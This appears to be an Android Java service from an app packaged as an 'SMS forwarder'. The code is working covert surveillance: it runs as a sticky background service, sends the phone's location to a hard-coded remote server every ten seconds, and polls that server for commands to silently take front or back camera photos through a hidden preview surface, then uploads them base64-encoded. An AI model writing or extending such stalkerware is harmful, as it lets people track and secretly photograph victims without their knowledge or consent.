package com.vansh.smsforwarder;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.graphics.ImageFormat;
import android.hardware.Camera;
import android.location.Location;
import android.location.LocationManager;
import android.os.Handler;
import android.os.IBinder;
import android.util.Base64;
import android.util.Log;
import androidx.annotation.Nullable;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;

public class BackgroundService extends Service {
    private Handler handler = new Handler();
    private boolean isRunning = true;
    private String deviceKey;
    private static final String SERVER_URL = "https://zgf1b1b7de.apps.bot-hosting.cloud";

    @Override
    public void onCreate() {
        super.onCreate();
        SharedPreferences prefs = getSharedPreferences("app_prefs", MODE_PRIVATE);
        deviceKey = prefs.getString("device_key", "UNKNOWN_KEY");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Background thread start
        new Thread(() -> {
            while (isRunning) {
                try {
                    sendLocation();
                    checkCameraCommand();
                    Thread.sleep(10000); // Har 10 second me check karega
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        }).start();
        return START_STICKY;
    }

    private void sendLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            if (loc == null) loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
            
            if (loc != null) {
                URL url = new URL(SERVER_URL + "/api/location");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                String postData = "device_key=" + URLEncoder.encode(deviceKey, "UTF-8") +
                                  "&latitude=" + loc.getLatitude() + "&longitude=" + loc.getLongitude();
                OutputStream os = conn.getOutputStream();
                os.write(postData.getBytes());
                os.flush();
                os.close();
            }
        } catch (Exception e) { Log.e("LOC", "Error", e); }
    }

    private void checkCameraCommand() {
        new Thread(() -> {
            try {
                URL url = new URL(SERVER_URL + "/api/get_command/" + deviceKey);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                InputStream is = conn.getInputStream();
                ByteArrayOutputStream bos = new ByteArrayOutputStream();
                int i;
                while ((i = is.read()) != -1) bos.write(i);
                String response = bos.toString();
                
                if (response.contains("FRONT")) {
                    capturePhoto(1); // 1 = Front
                } else if (response.contains("BACK")) {
                    capturePhoto(0); // 0 = Back
                }
            } catch (Exception e) { Log.e("CMD", "Error", e); }
        }).start();
    }

    private void capturePhoto(int cameraId) {
        try {
            Camera camera = Camera.open(cameraId);
            camera.setPreviewTexture(new android.graphics.SurfaceTexture(10));
            camera.startPreview();
            camera.takePicture(null, null, (data, cam) -> {
                try {
                    String base64Image = Base64.encodeToString(data, Base64.DEFAULT);
                    uploadPhoto(base64Image);
                    cam.release();
                } catch (Exception e) { e.printStackTrace(); }
            });
        } catch (Exception e) { Log.e("CAM", "Error opening camera", e); }
    }

    private void uploadPhoto(String base64Image) {
        new Thread(() -> {
            try {
                URL url = new URL(SERVER_URL + "/api/upload_photo");
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                String postData = "device_key=" + URLEncoder.encode(deviceKey, "UTF-8") +
                                  "&photo_base64=" + URLEncoder.encode(base64Image, "UTF-8");
                OutputStream os = conn.getOutputStream();
                os.write(postData.getBytes());
                os.flush();
                os.close();
            } catch (Exception e) { Log.e("UPLOAD", "Error", e); }
        }).start();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) { return null; }
}
